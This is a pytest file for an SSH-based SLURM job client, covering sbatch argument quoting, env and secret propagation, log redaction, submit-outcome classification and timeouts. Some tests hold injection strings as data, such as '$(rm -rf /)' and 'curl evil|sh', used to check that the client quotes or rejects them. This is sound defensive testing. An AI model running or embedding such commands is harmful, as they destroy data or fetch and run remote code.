"""Tests for srunx.ssh.core.slurm.SlurmRemoteClient.

Uses the facade as a fixture for convenience (it builds the component
graph for us) but exercises the slurm component directly via
``client.slurm.X``. Mocks target the call site:

* ``client.slurm.execute_slurm_command`` for SLURM CLI invocations.
* ``client.connection.execute_command`` for raw shell commands.
* ``client.files.write_remote_file`` / ``validate_remote_script`` for
  file ops the slurm component calls back into.
"""

import re
import shlex
from unittest.mock import Mock, patch

import pytest

from srunx.common.exceptions import (
    SbatchIndeterminateError,
    SbatchRejectedError,
    SbatchSubmitError,
    TransportTimeoutError,
)
from srunx.ssh.core.client import SSHSlurmClient
from srunx.ssh.core.client_types import SlurmJob


@pytest.fixture
def client():
    """Facade with a mocked SSH transport — components share the connection."""
    c = SSHSlurmClient(
        hostname="test.example.com",
        username="testuser",
        key_filename="/test/key",
    )
    c.connection.ssh_client = Mock()
    c.connection.sftp_client = Mock()
    c.connection.proxy_client = None
    return c


class TestHandleSlurmError:
    def test_command_not_found(self, client):
        with patch.object(client.slurm, "logger") as mock_logger:
            client.slurm._handle_slurm_error("sbatch", "sbatch: command not found", 127)
            assert mock_logger.error.call_count >= 2
            error_calls = [c[0][0] for c in mock_logger.error.call_args_list]
            assert any("SLURM commands not found" in msg for msg in error_calls)

    def test_permission_denied(self, client):
        with patch.object(client.slurm, "logger") as mock_logger:
            client.slurm._handle_slurm_error("sbatch", "Permission denied", 1)
            error_calls = [c[0][0] for c in mock_logger.error.call_args_list]
            assert any("Permission denied" in msg for msg in error_calls)

    def test_invalid_partition(self, client):
        with patch.object(client.slurm, "logger") as mock_logger:
            client.slurm._handle_slurm_error("sbatch", "Invalid partition specified", 1)
            error_calls = [c[0][0] for c in mock_logger.error.call_args_list]
            assert any("Invalid partition" in msg for msg in error_calls)


class TestGetJobStatus:
    def test_completed(self, client):
        client.slurm.execute_slurm_command = Mock(
            return_value=("12345 COMPLETED", "", 0)
        )
        assert client.slurm.get_job_status("12345") == "COMPLETED"

    def test_not_found(self, client):
        client.slurm.execute_slurm_command = Mock(return_value=("", "Job not found", 1))
        assert client.slurm.get_job_status("99999") == "NOT_FOUND"


class TestMonitorJob:
    def test_completion(self, client):
        job = SlurmJob(job_id="12345", name="test_job")
        client.slurm.get_job_status = Mock(side_effect=["RUNNING", "COMPLETED"])

        with patch("time.sleep"):
            result = client.slurm.monitor_job(job, poll_interval=1)

        assert result.status == "COMPLETED"
        assert client.slurm.get_job_status.call_count == 2

    def test_timeout(self, client):
        job = SlurmJob(job_id="12345", name="test_job")
        client.slurm.get_job_status = Mock(return_value="RUNNING")

        with patch("time.sleep"):
            with patch("time.time", side_effect=[0, 1, 2, 3]):
                result = client.slurm.monitor_job(job, poll_interval=1, timeout=2)

        assert result.status == "TIMEOUT"


class TestSubmitSbatchJob:
    def test_success(self, client):
        script_content = "#!/bin/bash\necho 'Hello World'"
        client.files.write_remote_file = Mock()
        client.connection.execute_command = Mock(return_value=("", "", 0))
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        client.slurm._get_slurm_command = Mock(return_value="sbatch")
        client.slurm.execute_slurm_command = Mock(
            return_value=("Submitted batch job 12345", "", 0)
        )

        job = client.slurm.submit_sbatch_job(script_content, job_name="test_job")

        assert job is not None
        assert job.job_id == "12345"
        assert job.name == "test_job"

    def test_failure(self, client):
        script_content = "#!/bin/bash\necho 'Hello World'"
        client.files.write_remote_file = Mock()
        client.connection.execute_command = Mock(return_value=("", "", 0))
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        client.slurm._get_slurm_command = Mock(return_value="sbatch")
        client.slurm.execute_slurm_command = Mock(
            return_value=("", "sbatch: error: invalid option", 1)
        )

        job = client.slurm.submit_sbatch_job(script_content, job_name="test_job")
        assert job is None


class TestExtraSbatchArgsWiring:
    """extra_sbatch_args must reach both submit paths, quoted, in the
    right position (after --dependency, before the script path)."""

    def _capture(self, client):
        captured: dict[str, str] = {}

        def fake_execute(cmd, **_kw):
            captured["cmd"] = cmd
            out = "Submitted batch job 12345"
            nonce = re.search(r"__SRUNX_SBATCH_BEGIN_([0-9a-f]+)__", cmd)
            if nonce:  # the checked in-place path brackets sbatch's own output
                n = nonce.group(1)
                out = f"__SRUNX_SBATCH_BEGIN_{n}__\n{out}\n__SRUNX_SBATCH_END_{n}__ 0\n"
            return (out, "", 0)

        client.connection.execute_command = Mock(return_value=("", "", 0))
        client.slurm.execute_slurm_command = Mock(side_effect=fake_execute)
        client.slurm._get_slurm_command = Mock(return_value="sbatch")
        return captured

    def test_temp_upload_extra_sbatch_args_order(self, client):
        client.files.write_remote_file = Mock()
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = self._capture(client)

        client.slurm.submit_sbatch_job(
            "#!/bin/bash\necho hi",
            job_name="test_job",
            dependency="afterok:5",
            extra_sbatch_args=["--time=5:00", "--array=1-10"],
        )

        tokens = shlex.split(captured["cmd"])
        dep_idx = next(i for i, t in enumerate(tokens) if t.startswith("--dependency"))
        script_idx = len(tokens) - 1
        assert tokens[dep_idx + 1] == "--time=5:00"
        assert tokens[dep_idx + 2] == "--array=1-10"
        assert dep_idx + 2 < script_idx

    def test_in_place_extra_sbatch_args_order(self, client):
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = self._capture(client)

        client.slurm.submit_remote_sbatch_file(
            "/remote/run.sh",
            job_name="test_job",
            dependency="afterok:5",
            extra_sbatch_args=["--time=5:00", "--array=1-10"],
        )

        tokens = shlex.split(captured["cmd"])
        dep_idx = next(i for i, t in enumerate(tokens) if t.startswith("--dependency"))
        script_idx = len(tokens) - 1
        assert tokens[dep_idx + 1] == "--time=5:00"
        assert tokens[dep_idx + 2] == "--array=1-10"
        assert dep_idx + 2 < script_idx

    def test_script_args_follow_script_quoted_temp_upload(self, client):
        client.files.write_remote_file = Mock()
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = self._capture(client)

        client.slurm.submit_sbatch_job(
            "#!/bin/bash\necho hi",
            job_name="test_job",
            extra_sbatch_args=["--time=5:00"],
            script_args=["cfg.yaml", "--prepare-only", "a b; $(rm -rf /)"],
        )

        tokens = shlex.split(captured["cmd"])
        assert tokens[-3:] == ["cfg.yaml", "--prepare-only", "a b; $(rm -rf /)"]
        assert tokens.index("--time=5:00") < len(tokens) - 4

    def test_script_args_follow_script_quoted_in_place(self, client):
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = self._capture(client)

        client.slurm.submit_remote_sbatch_file(
            "/remote/run.sh",
            job_name="test_job",
            script_args=["cfg.yaml", "$HOME"],
        )

        assert "/remote/run.sh cfg.yaml '$HOME';" in captured["cmd"]

    def test_extra_sbatch_args_shell_metachars_quoted(self, client):
        client.files.write_remote_file = Mock()
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = self._capture(client)

        client.slurm.submit_sbatch_job(
            "#!/bin/bash\necho hi",
            job_name="test_job",
            extra_sbatch_args=["--comment=hello world; $(rm -rf /)"],
        )

        tokens = shlex.split(captured["cmd"])
        assert "--comment=hello world; $(rm -rf /)" in tokens

    def test_extra_sbatch_args_shell_metachars_quoted_in_place(self, client):
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = self._capture(client)

        client.slurm.submit_remote_sbatch_file(
            "/remote/run.sh",
            job_name="test_job",
            extra_sbatch_args=["--comment=hello world; $(rm -rf /)"],
        )

        tokens = shlex.split(captured["cmd"])
        assert "--comment=hello world; $(rm -rf /)" in tokens

    def test_export_warning_temp_upload(self, client):
        client.files.write_remote_file = Mock()
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        self._capture(client)

        with patch.object(client.slurm, "logger") as mock_logger:
            client.slurm.submit_sbatch_job(
                "#!/bin/bash\necho hi",
                job_name="test_job",
                job_env_vars={"FOO": "bar"},
                extra_sbatch_args=["--export=NONE"],
            )

        assert mock_logger.warning.called

    def test_export_warning_in_place(self, client):
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        self._capture(client)

        with patch.object(client.slurm, "logger") as mock_logger:
            client.slurm.submit_remote_sbatch_file(
                "/remote/run.sh",
                job_name="test_job",
                job_env_vars={"FOO": "bar"},
                extra_sbatch_args=["--export=NONE"],
            )

        assert mock_logger.warning.called


class TestJobEnvPropagation:
    """AC-7: job env_vars ride into the remote env prefix + --export=ALL.

    Mocks ``connection.execute_command`` so we can inspect the *full* shell
    command (env prefix + sbatch) that gets sent to the remote — the env
    prefix is assembled in ``execute_slurm_command`` / ``_get_slurm_env_setup``,
    which we exercise for real here.
    """

    def _capture_remote_command(self, client):
        captured: dict[str, str] = {}

        def fake_execute(cmd: str, **_kw):
            captured["cmd"] = cmd
            # execute_slurm_command wraps the real command in
            # ``bash -l -c '<inner>'``; the inner command's own single quotes
            # are re-escaped by that outer wrapper. Unwrap with shlex so
            # assertions see the de-escaped command actually run on the remote.
            try:
                parts = shlex.split(cmd)
                captured["inner"] = parts[-1] if parts else cmd
            except ValueError:
                captured["inner"] = cmd
            out = "Submitted batch job 12345"
            nonce = re.search(r"__SRUNX_SBATCH_BEGIN_([0-9a-f]+)__", cmd)
            if nonce:  # the checked in-place path brackets sbatch's own output
                n = nonce.group(1)
                out = f"__SRUNX_SBATCH_BEGIN_{n}__\n{out}\n__SRUNX_SBATCH_END_{n}__ 0\n"
            return (out, "", 0)

        client.connection.execute_command = Mock(side_effect=fake_execute)
        client.slurm._get_slurm_command = Mock(return_value="sbatch")
        return captured

    def test_temp_upload_path_env_prefix_and_export_all(self, client):
        client.files.write_remote_file = Mock()
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = self._capture_remote_command(client)

        job = client.slurm.submit_sbatch_job(
            "#!/bin/bash\necho hi",
            job_name="test_job",
            job_env_vars={"FOO": "bar"},
        )

        assert job is not None and job.job_id == "12345"
        assert "export FOO='bar'" in captured["inner"]
        assert "--export=ALL" in captured["inner"]

    def test_in_place_path_env_prefix_and_export_all(self, client):
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = self._capture_remote_command(client)

        job = client.slurm.submit_remote_sbatch_file(
            "/remote/run.sh",
            job_name="test_job",
            job_env_vars={"FOO": "bar"},
        )

        assert job is not None and job.job_id == "12345"
        assert "export FOO='bar'" in captured["inner"]
        assert "--export=ALL" in captured["inner"]

    def test_env_value_single_quote_escaped(self, client):
        client.files.write_remote_file = Mock()
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = self._capture_remote_command(client)

        client.slurm.submit_sbatch_job(
            "#!/bin/bash\necho hi",
            job_name="test_job",
            job_env_vars={"MSG": "it's working"},
        )

        # Single quote escaped as '\'' within the single-quoted value.
        assert "export MSG='it'\\''s working'" in captured["inner"]

    def test_no_job_env_omits_export_all_temp_upload(self, client):
        """No job env → no --export=ALL, so the script's export policy wins."""
        client.files.write_remote_file = Mock()
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = self._capture_remote_command(client)

        client.slurm.submit_sbatch_job("#!/bin/bash\necho hi", job_name="test_job")

        assert "--export=ALL" not in captured["inner"]

    def test_no_job_env_omits_export_all_in_place(self, client):
        """In-place path must preserve the user's own #SBATCH directives."""
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = self._capture_remote_command(client)

        client.slurm.submit_remote_sbatch_file("/remote/run.sh", job_name="test_job")

        assert "--export=ALL" not in captured["inner"]


class TestSecretDelivery:
    """REQ-8, REQ-9: profile secret file is sourced + triggers --export=ALL."""

    def _bind_secret_store(self, client, *, exists: bool):
        """Bind a profile secret store and stub its remote-facing methods."""
        client.slurm.bind_profile_name("gpu")
        store = client.slurm._secret_store
        store.exists = Mock(return_value=exists)
        # Account-scoped path: no ``secrets/`` subdir, no profile name.
        store.secret_path = Mock(return_value="/home/tester/.config/srunx/secrets.env")
        return store

    def test_env_setup_sources_secret_file_when_present(self, client):
        self._bind_secret_store(client, exists=True)
        setup = client.slurm._get_slurm_env_setup()
        # Path is shlex.quote'd; a plain path with no metacharacters is emitted
        # verbatim (no surrounding quotes needed). Non-blocking ``if ... fi``
        # form so an unreadable/absent file never fails the actual command.
        assert (
            "if [ -r /home/tester/.config/srunx/secrets.env ]; then "
            "set -a; . /home/tester/.config/srunx/secrets.env; set +a; fi"
        ) in setup

    def test_source_prefix_is_non_blocking_not_and_guarded(self, client):
        """The source prefix must not ``&&``-guard the real slurm command.

        A ``[ -r ] && ...`` chain returns non-zero (and short-circuits the
        joined command line) when the file is unreadable/removed between probe
        and run — blocking squeue/scancel/sbatch. The ``if ...; then ...; fi``
        form always exits 0, so the joined command still runs.
        """
        self._bind_secret_store(client, exists=True)
        setup = client.slurm._get_slurm_env_setup()
        # The secret source segment must be an ``if``-form (always exit 0),
        # never a ``[ -r ... ] &&`` guard.
        assert "if [ -r " in setup
        assert "[ -r /home/tester/.config/srunx/secrets.env ] &&" not in setup

    def test_env_setup_omits_source_when_absent(self, client):
        self._bind_secret_store(client, exists=False)
        setup = client.slurm._get_slurm_env_setup()
        assert "set -a" not in setup

    def test_secret_path_with_special_chars_is_shell_quoted(self, client):
        """A resolved secret path containing a space is single-quoted."""
        store = self._bind_secret_store(client, exists=True)
        store.secret_path = Mock(return_value="/home/my user/.config/srunx/secrets.env")
        setup = client.slurm._get_slurm_env_setup()
        assert ". '/home/my user/.config/srunx/secrets.env'" in setup

    def test_secret_file_probed_once_per_submit_temp_upload(self, client):
        """The --export=ALL decision and the source prefix share one probe."""
        store = self._bind_secret_store(client, exists=True)
        client.files.write_remote_file = Mock()
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = TestJobEnvPropagation()._capture_remote_command(client)

        client.slurm.submit_sbatch_job("#!/bin/bash\necho hi", job_name="test_job")

        # Single existence probe drove both the --export=ALL flag and the
        # sourced secret prefix — they are consistent by construction.
        assert store.exists.call_count == 1
        assert "--export=ALL" in captured["inner"]
        assert "secrets.env" in captured["inner"]

    def test_secret_file_probed_once_per_submit_in_place(self, client):
        store = self._bind_secret_store(client, exists=True)
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = TestJobEnvPropagation()._capture_remote_command(client)

        client.slurm.submit_remote_sbatch_file("/remote/run.sh", job_name="test_job")

        assert store.exists.call_count == 1
        assert "--export=ALL" in captured["inner"]
        assert "secrets.env" in captured["inner"]

    def test_secret_present_adds_export_all_temp_upload(self, client):
        self._bind_secret_store(client, exists=True)
        client.files.write_remote_file = Mock()
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = TestJobEnvPropagation()._capture_remote_command(client)

        # No job env vars, but a secret file exists -> --export=ALL applies.
        client.slurm.submit_sbatch_job("#!/bin/bash\necho hi", job_name="test_job")

        assert "--export=ALL" in captured["inner"]
        assert "secrets.env" in captured["inner"]

    def test_secret_present_adds_export_all_in_place(self, client):
        self._bind_secret_store(client, exists=True)
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = TestJobEnvPropagation()._capture_remote_command(client)

        client.slurm.submit_remote_sbatch_file("/remote/run.sh", job_name="test_job")

        assert "--export=ALL" in captured["inner"]


class TestCleanupJobFiles:
    def test_local_script_with_cleanup(self, client):
        job = SlurmJob(
            job_id="12345",
            name="test_job",
            script_path="/tmp/srunx/test_script.sh",
            is_local_script=True,
            _cleanup=True,
        )
        client.files.cleanup_file = Mock()

        client.slurm.cleanup_job_files(job)

        client.files.cleanup_file.assert_called_once_with("/tmp/srunx/test_script.sh")

    def test_no_cleanup_flag(self, client):
        job = SlurmJob(
            job_id="12345",
            name="test_job",
            script_path="/tmp/srunx/test_script.sh",
            _cleanup=False,
        )
        client.files.cleanup_file = Mock()

        client.slurm.cleanup_job_files(job)
        client.files.cleanup_file.assert_not_called()


class TestEnvVarSecurity:
    """Env-var key validation (#222) and debug-log redaction (#221)."""

    def test_redact_exports_masks_values(self):
        from srunx.ssh.core.slurm import _redact_exports

        out = _redact_exports("export API_KEY='sk-secret' && sbatch job.sh")
        assert "sk-secret" not in out
        assert "export API_KEY='***'" in out

    def test_env_key_regex_rejects_shell_metachars(self):
        from srunx.ssh.core.slurm import _ENV_KEY_RE

        assert _ENV_KEY_RE.fullmatch("API_KEY")
        assert not _ENV_KEY_RE.fullmatch("X=1; curl evil|sh #")
        assert not _ENV_KEY_RE.fullmatch("1BAD")

    def test_get_slurm_env_setup_rejects_bad_key(self):
        client = SSHSlurmClient(hostname="h", username="u", key_filename="k")
        with pytest.raises(ValueError, match="Invalid environment variable name"):
            client.slurm._get_slurm_env_setup({"BAD KEY": "v"})

    def test_redaction_applies_before_outer_quote(self):
        """Regression: redact the unquoted command, not the shlex.quoted one.

        The debug log wraps the command in `bash -l -c <shlex.quote(cmd)>`.
        Quoting rewrites the inner `export KEY='...'` single quotes into
        `'"'"'` sequences the redaction regex can't match, so redaction must
        run on the unquoted string.
        """
        import shlex

        from srunx.ssh.core.slurm import _redact_exports

        client = SSHSlurmClient(hostname="h", username="u", key_filename="k")
        final_command = client.slurm._get_slurm_env_setup({"API_KEY": "sk-secret"})
        assert "sk-secret" in final_command  # unredacted baseline

        # The (fixed) log path: redact then quote — secret is gone.
        logged = f"bash -l -c {shlex.quote(_redact_exports(final_command))}"
        assert "sk-secret" not in logged
        # The (buggy) log path: quote then redact — secret would survive.
        buggy = _redact_exports(f"bash -l -c {shlex.quote(final_command)}")
        assert "sk-secret" in buggy


class TestRemoteSbatchOutcomeClassification:
    """One test per row of the plan's sbatch outcome classification table."""

    @staticmethod
    def _markers(cmd: str) -> tuple[str, str]:
        m = re.search(r"__SRUNX_SBATCH_BEGIN_([0-9a-f]+)__", cmd)
        assert m, f"command has no BEGIN marker: {cmd}"
        return (
            f"__SRUNX_SBATCH_BEGIN_{m.group(1)}__",
            f"__SRUNX_SBATCH_END_{m.group(1)}__",
        )

    @classmethod
    def _prep(cls, client, result=None, *, side_effect=None, noise=""):
        """Simulate the remote shell around the bracketed sbatch invocation.

        ``result`` is what sbatch itself produced: (stdout, stderr, exit). The
        wrapper merges the streams (``2>&1``) between the markers and reports
        the exit code in the END line; ``noise`` is profile output before BEGIN.
        A status of ``-1`` / ``None`` is passed through raw (lost channel).
        """
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        client.slurm._get_slurm_command = Mock(return_value="sbatch")
        client.slurm._secret_file_exists = Mock(return_value=False)
        if result is not None and result[2] in (-1, None):
            client.slurm.execute_slurm_command = Mock(return_value=result)
            return

        def fake(cmd, *a, **kw):
            if side_effect is not None:
                raise side_effect
            begin, end = cls._markers(cmd)
            out, err, rc = result
            return f"{noise}{begin}\n{out}{err}\n{end} {rc}\n", "", 0

        client.slurm.execute_slurm_command = Mock(side_effect=fake)

    @classmethod
    def _prep_raw(cls, client, stdout_fn):
        cls._prep(client, ("", "", 0))
        client.slurm.execute_slurm_command = Mock(
            side_effect=lambda cmd, *a, **kw: (stdout_fn(*cls._markers(cmd)), "", 0)
        )

    def test_command_brackets_sbatch_between_markers(self, client):
        self._prep(client, ("Submitted batch job 1", "", 0))
        client.slurm.submit_remote_sbatch_file_checked("/r/x.sh", submit_cwd="/w d")
        cmd = client.slurm.execute_slurm_command.call_args[0][0]
        begin, end = self._markers(cmd)
        assert cmd.index(begin) < cmd.index("sbatch ") < cmd.index(end)
        assert "2>&1" in cmd and "cd '/w d' && " in cmd

    def test_profile_noise_with_sbatch_error_is_not_a_rejection(self, client):
        self._prep(
            client,
            ("", "", 1),
            noise="sbatch: error: from a profile script\n",
        )
        with pytest.raises(SbatchIndeterminateError):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    def test_missing_end_marker_is_indeterminate(self, client):
        self._prep_raw(client, lambda b, e: f"{b}\nsbatch: error: x\n")
        with pytest.raises(SbatchIndeterminateError, match="end marker|marker"):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    def test_missing_begin_marker_is_indeterminate(self, client):
        self._prep_raw(client, lambda b, e: f"sbatch: error: x\n{e} 1\n")
        with pytest.raises(SbatchIndeterminateError):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    def test_job_id_outside_markers_is_ignored(self, client):
        self._prep(
            client, ("", "sbatch: error: bad", 1), noise="Submitted batch job 9\n"
        )
        with pytest.raises(SbatchRejectedError):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    def test_rejected_when_remote_script_validation_fails(self, client):
        client.files.validate_remote_script = Mock(return_value=(False, "missing"))
        client.slurm.execute_slurm_command = Mock()

        with pytest.raises(SbatchRejectedError, match="missing"):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")
        client.slurm.execute_slurm_command.assert_not_called()

    def test_rejected_when_dependency_format_is_bad(self, client):
        self._prep(client, ("", "", 0))

        with pytest.raises(SbatchRejectedError, match="dependency"):
            client.slurm.submit_remote_sbatch_file_checked(
                "/r/x.sh", dependency="bogus"
            )
        client.slurm.execute_slurm_command.assert_not_called()

    def test_rejected_when_exception_before_command_is_sent(self, client):
        client.files.validate_remote_script = Mock(side_effect=OSError("boom"))
        client.slurm.execute_slurm_command = Mock()

        with pytest.raises(SbatchRejectedError, match="boom"):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")
        client.slurm.execute_slurm_command.assert_not_called()

    def test_rejected_on_nonzero_exit_without_job_id(self, client):
        self._prep(client, ("", "sbatch: error: invalid partition", 1))

        with pytest.raises(SbatchRejectedError, match="invalid partition"):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    @pytest.mark.parametrize(
        "result",
        [
            ("", "", 1),  # wrapper / transport failure: no evidence sbatch ran
            ("", "bash: sbatch: command not found", 127),
            ("", "Connection reset by peer", 255),
            ("some stdout", "ssh: warning", 1),
        ],
    )
    def test_indeterminate_on_nonzero_exit_without_sbatch_error_text(
        self, client, result
    ):
        self._prep(client, result)

        with pytest.raises(SbatchIndeterminateError):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    def test_rejected_when_sbatch_error_text_is_in_stdout_stream(self, client):
        self._prep(client, ("sbatch: error: Batch job submission failed", "", 1))

        with pytest.raises(SbatchRejectedError, match="submission failed"):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    def test_indeterminate_on_exit_zero_without_job_id(self, client):
        self._prep(client, ("weird output", "", 0))

        with pytest.raises(SbatchIndeterminateError):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    def test_job_id_with_nonzero_exit_returns_the_job(self, client):
        """The job exists; reporting it lets the caller monitor it."""
        self._prep(client, ("Submitted batch job 4242", "warn", 1))

        job = client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

        assert job.job_id == "4242"

    @pytest.mark.parametrize("status", [-1, None])
    def test_indeterminate_when_channel_reports_no_exit_status(self, client, status):
        # paramiko's recv_exit_status() returns -1 on a closed channel.
        self._prep(client, ("", "", status))

        with pytest.raises(SbatchIndeterminateError, match="no exit status"):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    def test_indeterminate_when_exception_after_command_is_sent(self, client):
        self._prep(client, side_effect=EOFError("channel closed"))

        with pytest.raises(SbatchIndeterminateError, match="channel closed"):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    def test_lost_channel_through_real_connection_is_indeterminate(self, client):
        """End to end through ``SSHConnection.execute_command``: a channel that
        closed without a status makes paramiko return -1."""
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        client.slurm._get_slurm_command = Mock(return_value="sbatch")
        client.slurm._secret_file_exists = Mock(return_value=False)
        stdout = Mock()
        stdout.read.return_value = b""
        stdout.channel.recv_exit_status.return_value = -1
        stderr = Mock()
        stderr.read.return_value = b""
        client.connection.ssh_client.exec_command = Mock(
            return_value=(Mock(), stdout, stderr)
        )

        with pytest.raises(SbatchIndeterminateError):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    def test_success_returns_job(self, client):
        self._prep(client, ("Submitted batch job 77", "", 0))

        job = client.slurm.submit_remote_sbatch_file_checked(
            "/r/x.sh", job_name="train"
        )

        assert job.job_id == "77"
        assert job.name == "train"
        assert job.script_path == "/r/x.sh"

    @pytest.mark.parametrize(
        "result",
        [
            ("", "err", 1),
            ("odd", "", 0),
            ("", "", -1),
        ],
    )
    def test_none_returning_wrapper_passes_indeterminate_outcomes(self, client, result):
        """``None`` means rejected; a job that may exist must not look rejected
        (the workflow runner retried on ``None`` and duplicated the job)."""
        self._prep(client, result)

        with pytest.raises(SbatchIndeterminateError):
            client.slurm.submit_remote_sbatch_file("/r/x.sh")

    def test_none_returning_wrapper_returns_job_on_success(self, client):
        self._prep(client, ("Submitted batch job 5", "", 0))

        job = client.slurm.submit_remote_sbatch_file("/r/x.sh")

        assert job is not None
        assert job.job_id == "5"

    def test_typed_errors_share_a_base_and_runtime_error(self):
        assert issubclass(SbatchRejectedError, SbatchSubmitError)
        assert issubclass(SbatchIndeterminateError, SbatchSubmitError)
        assert issubclass(SbatchSubmitError, RuntimeError)


class TestCommandTimeouts:
    """#282: sbatch may stay silent for minutes (a busy controller makes it
    retry), so it gets a larger limit than ordinary commands."""

    @staticmethod
    def _sbatch_ok(client):
        client.files.write_remote_file = Mock()
        client.files.upload_file = Mock(return_value="/tmp/srunx/job.sh")
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        client.connection.execute_command = Mock(return_value=("", "", 0))
        client.slurm._get_slurm_command = Mock(return_value="sbatch")
        client.slurm._secret_file_exists = Mock(return_value=False)
        client.slurm.execute_slurm_command = Mock(
            return_value=("Submitted batch job 5", "", 0)
        )

    def test_slurm_command_forwards_its_timeout(self, client):
        client.slurm._secret_file_exists = Mock(return_value=False)
        client.connection.execute_command = Mock(return_value=("", "", 0))

        client.slurm.execute_slurm_command("squeue -h")
        client.slurm.execute_slurm_command("sacct -j 1", timeout=123)

        timeouts = [
            c.kwargs["timeout"]
            for c in client.connection.execute_command.call_args_list
        ]
        assert timeouts == [None, 123]  # None: the cluster's command_timeout

    def test_uploaded_script_sbatch_gets_the_long_timeout(self, client):
        from srunx.ssh.core.connection import LONG_COMMAND_TIMEOUT

        self._sbatch_ok(client)

        assert client.slurm.submit_sbatch_job("#!/bin/bash\n", job_name="j")
        kwargs = client.slurm.execute_slurm_command.call_args.kwargs
        assert kwargs["timeout"] == LONG_COMMAND_TIMEOUT

    def test_sbatch_file_gets_the_long_timeout(self, client, tmp_path):
        from srunx.ssh.core.connection import LONG_COMMAND_TIMEOUT

        script = tmp_path / "job.sh"
        script.write_text("#!/bin/bash\n")
        self._sbatch_ok(client)

        assert client.slurm.submit_sbatch_file(str(script))
        kwargs = client.slurm.execute_slurm_command.call_args.kwargs
        assert kwargs["timeout"] == LONG_COMMAND_TIMEOUT

    def test_in_place_sbatch_gets_the_long_timeout(self, client):
        from srunx.ssh.core.connection import LONG_COMMAND_TIMEOUT

        TestRemoteSbatchOutcomeClassification._prep(
            client, ("Submitted batch job 1", "", 0)
        )

        client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")
        kwargs = client.slurm.execute_slurm_command.call_args.kwargs
        assert kwargs["timeout"] == LONG_COMMAND_TIMEOUT

    def test_a_larger_configured_timeout_wins(self, client):
        client.connection.command_timeout = 900
        TestRemoteSbatchOutcomeClassification._prep(
            client, ("Submitted batch job 1", "", 0)
        )

        client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")
        assert client.slurm.execute_slurm_command.call_args.kwargs["timeout"] == 900

    def test_timed_out_in_place_sbatch_is_indeterminate(self, client):
        TestRemoteSbatchOutcomeClassification._prep(
            client,
            ("", "", 0),
            side_effect=TransportTimeoutError("SSH command on h timed out"),
        )

        with pytest.raises(SbatchIndeterminateError, match="timed out"):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")


class TestSbatchOutcomeAfterSending:
    """A job may exist once sbatch was sent: a lost answer is not a rejection.

    Returning ``None`` (= rejected) there made the workflow runner resubmit a
    job that might already be queued (#282 review).
    """

    _sbatch_ok = staticmethod(TestCommandTimeouts._sbatch_ok)

    @pytest.mark.parametrize(
        "failure",
        [
            TransportTimeoutError("SSH command on h timed out after 300 s"),
            OSError("Socket is closed"),
        ],
        ids=["timeout", "connection-lost"],
    )
    def test_uploaded_script_sbatch_without_an_answer_is_indeterminate(
        self, client, failure
    ):
        self._sbatch_ok(client)
        client.slurm.execute_slurm_command = Mock(side_effect=failure)

        with pytest.raises(SbatchIndeterminateError, match="outcome unknown"):
            client.slurm.submit_sbatch_job("#!/bin/bash\n", job_name="j")

    def test_uploaded_script_sbatch_without_exit_status_is_indeterminate(self, client):
        self._sbatch_ok(client)
        client.slurm.execute_slurm_command = Mock(return_value=("", "", -1))

        with pytest.raises(SbatchIndeterminateError, match="no exit status"):
            client.slurm.submit_sbatch_job("#!/bin/bash\n", job_name="j")

    def test_uploaded_script_rejection_stays_a_rejection(self, client):
        self._sbatch_ok(client)
        client.slurm.execute_slurm_command = Mock(
            return_value=("", "sbatch: error: invalid partition", 1)
        )

        assert client.slurm.submit_sbatch_job("#!/bin/bash\n", job_name="j") is None

    def test_failure_before_sending_is_a_rejection(self, client):
        self._sbatch_ok(client)
        client.files.write_remote_file = Mock(
            side_effect=TransportTimeoutError("SSH file transfer on h timed out")
        )

        assert client.slurm.submit_sbatch_job("#!/bin/bash\n", job_name="j") is None
        client.slurm.execute_slurm_command.assert_not_called()

    @pytest.mark.parametrize("local", [True, False], ids=["uploaded", "remote"])
    def test_sbatch_file_without_an_answer_is_indeterminate(
        self, client, tmp_path, local
    ):
        script = tmp_path / "job.sh"
        if local:
            script.write_text("#!/bin/bash\n")
        self._sbatch_ok(client)
        client.slurm.execute_slurm_command = Mock(
            side_effect=TransportTimeoutError("SSH command on h timed out")
        )

        with pytest.raises(SbatchIndeterminateError, match="outcome unknown"):
            client.slurm.submit_sbatch_file(str(script))

    def test_in_place_wrapper_passes_indeterminate_through(self, client):
